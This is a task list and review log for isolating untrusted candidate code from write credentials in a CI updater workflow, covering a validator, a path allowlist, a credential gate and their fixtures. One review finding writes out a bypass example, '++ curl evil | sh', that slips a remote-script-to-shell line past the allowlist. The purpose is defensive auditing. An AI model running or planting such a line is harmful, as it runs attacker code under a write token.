# Tasks: Candidate credential isolation

**Input**: `specs/136-candidate-credential-isolation/` (plan.md, spec.md, research.md, data-model.md, contracts/candidate-result.md, quickstart.md)

**Tests**: Fixture-driven gate self-tests are required by Constitution Principle VIII (every failure branch fixtured), so test tasks are included.

**Starting point**: `prepare-candidate`, `verify`, `e2e-scaffold`, `e2e-agent` are already credential-free; `prepare`, `e2e-stage`, `act` are credentialed. Tasks build only what remains. Comments in workflows are load-bearing: after any workflow edit, run the gates for the changed files by name (`python .github/scripts/run-local-gates.py <name>`); the full suite runs after the agent step.

## Format: `[ID] [P?] [Story] Description`

## Phase 1: Setup

- [X] T001 Read `.github/workflows/auto-update-spec-kit.yml`, `.github/scripts/verify-gate-suite-credential-free.py` and `specs/136-candidate-credential-isolation/contracts/candidate-result.md`; note where `prepare`, `e2e-stage`, `act` consume candidate outputs and artifacts (no file change; record findings in the PR description)
- [X] T002 [P] Create fixture directory `.github/scripts/fixtures/candidate-isolation/` with a README listing one fixture per failure branch

## Phase 2: Foundational (blocks all stories)

- [X] T003 Implement `.github/scripts/validate_candidate_result.py`: the single home of FR-004 validation of the envelope; enforce `Candidate result envelope.schema`, `.kind`, `.run-id`, `.run-attempt`, `.version`, `.outcome`, `.payload`, `.diagnostics` per data-model.md, unknown-key refusal, size bounds (check size before parse), payload sha256/bytes match, claimed-outcome vs artifact agreement (claim read from env, checked against `{true,false,''}`), and emit `Validation outcome.accepted`, `.refusal-reason`, `.action` (data-model.md) as step outputs; a failure claim always yields `failure-arm`
- [X] T004 [P] Add fixtures in `.github/scripts/fixtures/candidate-isolation/` for every `refusal-reason` (missing, malformed, wrong-run, stale-attempt, oversized, hash-mismatch, claim-disagrees) plus accepted pass, carried-over attempt accepted, failure claim without artifact, and instruction-like `diagnostics` treated as data
- [X] T005 Add self-test (built as `.github/scripts/verify-candidate-result-validator.py`, because gate wiring requires a verify-* name) running T004 fixtures against T003 (depends on T003, T004); registered as a Gate 195 step in `lint-workflows.yml`, which `run-local-gates.py` derives

**Checkpoint**: validator exists and is fixtured.

## Phase 3: User Story 2 - Updater still opens and reports on the PR (P1) 🎯 MVP

**Goal**: credentialed jobs validate candidate results as data, reject disallowed diffs, and route every refusal to today's failure arm, with output unchanged for valid results.

**Independent Test**: fixtures for valid pass, tampered, stale, oversized, disagreeing, and out-of-allowlist diff; valid pass yields the same PR/labels as today.

- [X] T006 [P] [US2] Implement `.github/scripts/check_version_bump_paths.py` (FR-005): allow `.specify/**` except `.specify/memory/**`, `.claude/skills/speckit-*/**`, and `.github/actions/wing-commander-preflight/action.yml` only for the `SPECKIT_SUPPORTED_VERSION` line; check both sides of renames; reject symlinks, mode changes outside `.specify/scripts`, `..` and absolute paths (per `Version-bump path allowlist` in data-model.md)
- [X] T007 [P] [US2] Add allowlist fixtures in `.github/scripts/fixtures/candidate-isolation/` (workflow edit, `.github/actions/` other file, preflight action other line, `.specify/memory/`, `.claude/` non-speckit, rename into forbidden path, symlink, allowed bump) and self-test (built as `.github/scripts/verify-version-bump-paths.py`); registered as a Gate 195 step in `lint-workflows.yml`
- [X] T008 [US2] In `.github/workflows/auto-update-spec-kit.yml` job `prepare`, call `validate_candidate_result.py` (kind `prepare-diff`, `WANT_ATTEMPT` from producing job's `diagnostics-attempt` in `env:`) and `check_version_bump_paths.py` before the branch push; candidate outputs only in `if:`/`env:`, never in `run:` text (depends on T003, T006)
- [X] T009 [US2] In `auto-update-spec-kit.yml` job `act`, route every validator/allowlist refusal into the existing failure arm (`auto-update:failed` label, `failed=<version>` hold, FR-013), report the refusal reason visibly on the issue, and ensure a failure claim takes the arm with or without a valid artifact (depends on T008)
- [X] T010 [US2] In `auto-update-spec-kit.yml` make candidate jobs (`prepare-candidate`, `verify`, `e2e-agent`) upload `candidate-result.json` envelopes with run-id, run-attempt, outcome, version, payload hash and size (kinds `prepare-diff`, `verify`, `e2e-agent`) without adding credentials (depends on T003)
- [X] T011 [US2] In `auto-update-spec-kit.yml` job `verify`/`act`, validate the `verify` envelope (kind `verify`) and act on a pass only when output and artifact agree (FR-003) (depends on T010)
- [X] T012 [US2] Add a workflow-shape fixture and check that no new unconditional job is added and new steps sit behind existing candidate `if:` guards (FR-009), in `.github/scripts/fixtures/candidate-isolation/` and the gate from T017

**Checkpoint**: US2 complete; valid candidates behave as today, bad ones fail closed.

## Phase 4: User Story 1 - Candidate never runs beside a write credential (P1)

**Goal**: end-to-end push validates the agent's artifact in the credentialed `e2e-stage`, and a refusal gates the tier.

**Independent Test**: `e2e-agent` job holds no credential; refused agent pass claim fails `verify`'s end-to-end tier.

- [X] T013 [US1] In `auto-update-spec-kit.yml` job `e2e-stage`, validate `e2e-agent`'s envelope (kind `e2e-agent`) as data before the scratch push; on refusal fail the job or set relayed `passed=false` so `verify`'s end-to-end tier fails and the candidate takes the failure arm (FR-007, FR-013) (depends on T003, T010)
- [X] T014 [US1] Confirm and, if missing, remove from `e2e-scaffold` and `e2e-agent` any repository or scratch-scoped credential route (context step, secrets, write permissions, `id-token: write`) in `auto-update-spec-kit.yml` (FR-001) — confirmed by Gate 195 passing on the current workflow
- [X] T015 [P] [US1] Add a fixture for the refused e2e pass claim (missing, invalid, disagreeing artifact) asserting end-to-end tier failure, in `.github/scripts/fixtures/candidate-isolation/`

## Phase 5: User Story 3 - A later edit cannot reintroduce the credential (P2)

**Goal**: a registered gate with a job classification register.

**Independent Test**: add a context step, secret, or write permission to a candidate job in a scratch copy; gate fails naming job and route.

- [X] T016 [P] [US3] Create `.github/scripts/candidate-job-classes.json` with `Job classification register` entries (`workflow`, `job`, `class`): candidate `prepare-candidate`, `verify`, `e2e-scaffold`, `e2e-agent`; credentialed `prepare`, `e2e-stage`, `act`
- [X] T017 [US3] Implement `.github/scripts/verify-candidate-credential-isolation.py` (FR-008, FR-010): scan every workflow that can run an unadopted release; fail on unclassified candidate-running jobs, any credential route in a candidate job (context step, `secrets.*`, App-token action, write permissions including `id-token: write`, credential inputs), and any credentialed job that runs candidate code, starts an agent session over candidate code/results, or interpolates a candidate job output into `run:` text (depends on T016)
- [X] T018 [P] [US3] Add one failing fixture per gate branch and one passing fixture in `.github/scripts/fixtures/candidate-isolation/gate/`; the gate runs them as its own self-test
- [X] T019 [US3] Register the gate as Gate 195 in `lint-workflows.yml` (which `run-local-gates.py` derives) and confirm it passes on current workflows (depends on T017, T018)

## Phase 6: Polish & documentation

- [X] T020 [P] Update `docs/reference.md` to describe the candidate/credentialed split, validator, allowlist, and new gate (FR-012)
- [X] T021 [P] Amend `specs/027-auto-update-spec-kit/contracts/auto-update-spec-kit-workflow.md` for result validation, allowlist, output-and-artifact agreement and the failure arm for every refusal (FR-012)
- [X] T022 [P] Amend `specs/034-e2e-verification-tier/contracts/e2e-verification-tier.md` so `e2e-stage`'s refusal of `e2e-agent`'s pass claim fails the end-to-end tier (FR-007, FR-012)
- [X] T023 Run `review-step-gating` and `container-shell-safety` checks on the changed workflow `if:` and `run:` steps in `auto-update-spec-kit.yml`; walk `specs/136-candidate-credential-isolation/quickstart.md`

## Phase 7: Maintainer follow-up

- [ ] T024 [maintainer] After merge, re-drive one updater run (`gh workflow run` on the updater wrapper) against a candidate and record evidence on the PR that the new validation path ran (`prove-after-merge`)

## Dependencies & Execution Order

- Phase 1 → Phase 2 → stories. US2 (MVP) first; US1 depends on envelope uploads (T010); US3 is independent of US1/US2 apart from T012's fixture using the gate.
- Polish after stories; T024 after merge.

## Parallel Opportunities

- T002 with T001; T004 with T003; T006/T007 with T003; T015, T016, T018 each in separate files; T020–T022 together.

## Implementation Strategy

MVP = Phases 1–3 (validator, allowlist, failure-arm routing). Then US1 (e2e gating), then US3 (gate), then docs and proof. Phases 1-2 have 5 tasks; US2 7; US1 3; US3 4; Polish 4; Maintainer 1.

## Review Gate Round 1 Findings

- [X] Review finding: Preflight action.yml allowlist accepts any changed line that merely mentions SPECKIT_SUPPORTED_VERSION

  preflight_lines_ok matches the substring, so a malicious step with a trailing comment naming the constant passes and is committed under the App token.

  - .github/scripts/check_version_bump_paths.py

  Detail: Require each changed line to match the version assignment itself, require equal added and removed counts, and add a bypass fixture.

- [X] Review finding: Credential-isolation gate ignores job-level env/with/container/services and non-lowercase-hyphen secret names

  Only entries in steps: are scanned, and CRED_SECRET matches only lowercase hyphenated names, so a candidate job can gain a credential route while the gate stays green.

  - .github/scripts/verify-candidate-credential-isolation.py

  Detail: Scan json.dumps(job) minus steps, make the name pattern case-insensitive and accept - and _, and add fixtures.

- [X] Review finding: Validate-the-candidate-result step in prepare has no if: guard, so non-candidate paths fail with 'missing'

  The step reads needs.prepare-candidate outputs unconditionally; when prepare-candidate did not run, the validator refuses and prepare fails, which conflicts with FR-009.

  - .github/workflows/auto-update-spec-kit.yml

  Detail: Gate the step with the same condition as the download step and add a t9 fixture for the no-candidate path.

- [X] Review finding: Unclassified-job check only catches direct needs on candidate jobs and scans only run: text for candidate outputs

  Transitive dependants, and interpolation of needs.<cand>.outputs in with:, script: or env:, escape the gate.

  - .github/scripts/verify-candidate-credential-isolation.py

  Detail: Compute the transitive needs closure and scan run, with and script values.

- [X] Review finding: Mode check skips added files, so a new 100755 file outside .specify/scripts is accepted

  Entries whose old or new mode is 000000 are skipped, so a new executable under .specify/ or .claude/skills/speckit-* lands in the bump commit.

  - .github/scripts/check_version_bump_paths.py

  Detail: Reject new_mode 100755 on added files outside .specify/scripts/ and add a fixture.

- [X] Review finding: prepare-candidate upload uses a candidate* glob in RUNNER_TEMP rather than a dedicated directory

  Any stray candidate-* file or directory in the runner temp dir would be uploaded and could change the artifact root.

  - .github/workflows/auto-update-spec-kit.yml

  Detail: Put the two files in a dedicated directory, as e2e-handoff and verify-handoff do.

- [X] Review finding: WANT_ATTEMPT is not validated as digits, so an empty claim reports stale-attempt

  If the producing job was skipped its output is empty, and every artifact is refused as stale-attempt instead of missing or invalid-claim.

  - .github/scripts/validate_candidate_result.py

  Detail: Validate want_attempt against DIGITS and refuse it with a distinct reason, per data-model and research D2.

- [X] Review finding: Payload hash opens the file by path after lstat, with a single large read and no O_NOFOLLOW

  A swap between lstat and open could make the validator hash a different file than it size-checked, and the read pulls up to 10 MiB in one call.

  - .github/scripts/validate_candidate_result.py

  Detail: Open with O_NOFOLLOW, fstat the descriptor and hash in chunks. The window is small because the artifact is already downloaded.

## Review Gate Round 2 Findings

- [ ] Review finding: preflight_lines_ok skips content lines starting with +++/---, bypassing the allowlist

  Added lines whose text begins with '++' (or removed lines beginning '--') are treated as diff headers and are neither validated against ASSIGN nor counted in the added/removed balance.

  - .github/scripts/check_version_bump_paths.py

  Detail: A line like '++ curl evil | sh' next to a legit SPECKIT_SUPPORTED_VERSION bump passes. Skip headers only before the first @@ hunk and add a '+++ payload' fixture.

- [ ] Review finding: Credentialed-job gate misses needs['x'].outputs / toJSON(needs) interpolation and env-routed values

  The check only reads run/with and matches the literal 'needs.<job>.outputs.' spelling, so bracket-form needs, toJSON(needs), and env: values reaching a run: are not detected.

  - .github/scripts/verify-candidate-credential-isolation.py

  Detail: Match needs\s*(\.|\[) and toJSON(needs, and scan env: values that land in a run: via ${{ }} in the same step.

- [ ] Review finding: Version mismatch in validate_candidate_result is reported as 'malformed'

  A WANT_VERSION mismatch has no dedicated refusal reason, so a well-formed envelope for a different version is reported as 'malformed'.

  - .github/scripts/validate_candidate_result.py

  Detail: Add a 'wrong-version' reason and fixture, or fold it into claim-disagrees explicitly in data-model.md.

- [ ] Review finding: Validator self-test has no want_version case

  The WANT_VERSION branch and its env wiring in main() have no failing fixture, although all three credentialed consumers set it.

  - .github/scripts/verify-candidate-result-validator.py

  Detail: Add a want_version case key and a wrong-version-refused case.

- [ ] Review finding: Failed verify envelope write turns a genuine pass into a mislabelled failure

  If the jq envelope write fails, only a warning is logged. act then refuses the pass as 'missing' and takes the failure arm with a misleading message.

  - .github/workflows/auto-update-spec-kit.yml

  Detail: Fail-closed but mislabelled. Reword the warning to say a missing envelope turns a pass into a failure, or retry the write.
